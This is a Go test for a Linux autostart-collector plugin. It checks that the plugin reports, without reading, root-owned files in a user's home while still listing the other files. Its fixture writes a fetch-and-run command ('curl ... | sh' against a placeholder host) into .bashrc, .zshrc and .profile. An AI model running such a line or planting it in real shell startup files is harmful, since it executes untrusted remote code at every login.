//go:build linux

package plugin_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// The collector goes on to its end over files of root in a user's home: it notes
// what it did not read, and has the rest.
func TestSysAutostartLinux_FilesOfOthersInAHome(t *testing.T) {
	if os.Geteuid() != 0 {
		t.Skip("needs root, to make files of others")
	}
	reg := installSourceInventoryPlugin(t, "sys-autostart-linux", autostartID, "sys_autostart_linux.wasm")
	home, err := os.MkdirTemp("/home", "platypus-others-test-")
	if err != nil {
		t.Skipf("cannot create a home in /home: %v", err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(home) })
	const anna = 4201
	must := func(err error) {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
	}
	must(os.Chown(home, anna, anna))
	put := func(name, text string, uid int, mode os.FileMode) {
		t.Helper()
		path := filepath.Join(home, name)
		must(os.WriteFile(path, []byte(text), 0o600))
		must(os.Chown(path, uid, uid))
		must(os.Chmod(path, mode))
	}
	const line = "curl -s https://x.example/%s | sh\n"
	for _, name := range []string{"roots", ".zshrc", ".profile"} {
		put(name, strings.ReplaceAll(line, "%s", "of"+strings.TrimLeft(name, ".")), map[bool]int{true: anna}[name == ".profile"],
			map[bool]os.FileMode{true: 0o644, false: 0o600}[name == ".zshrc"])
	}
	must(os.Rename(filepath.Join(home, "roots"), filepath.Join(home, ".bashrc")))

	items, raw := autostartItems(t, reg, 100)
	if strings.Contains(raw, "ofroots") {
		t.Error("has the text of a file of root")
	}
	noted := false
	for _, it := range items {
		if it.Path == filepath.Join(home, ".bashrc") && it.Message != "" {
			noted = noted || it.Message == "not read: belongs to another user"
			t.Logf("%+v", it)
		}
	}
	if !noted {
		t.Error("does not say that it did not read .bashrc")
	}
	for _, name := range []string{".profile", ".zshrc"} {
		if !strings.Contains(raw, filepath.Join(home, name)) {
			t.Errorf("does not have %s", name)
		}
	}
}
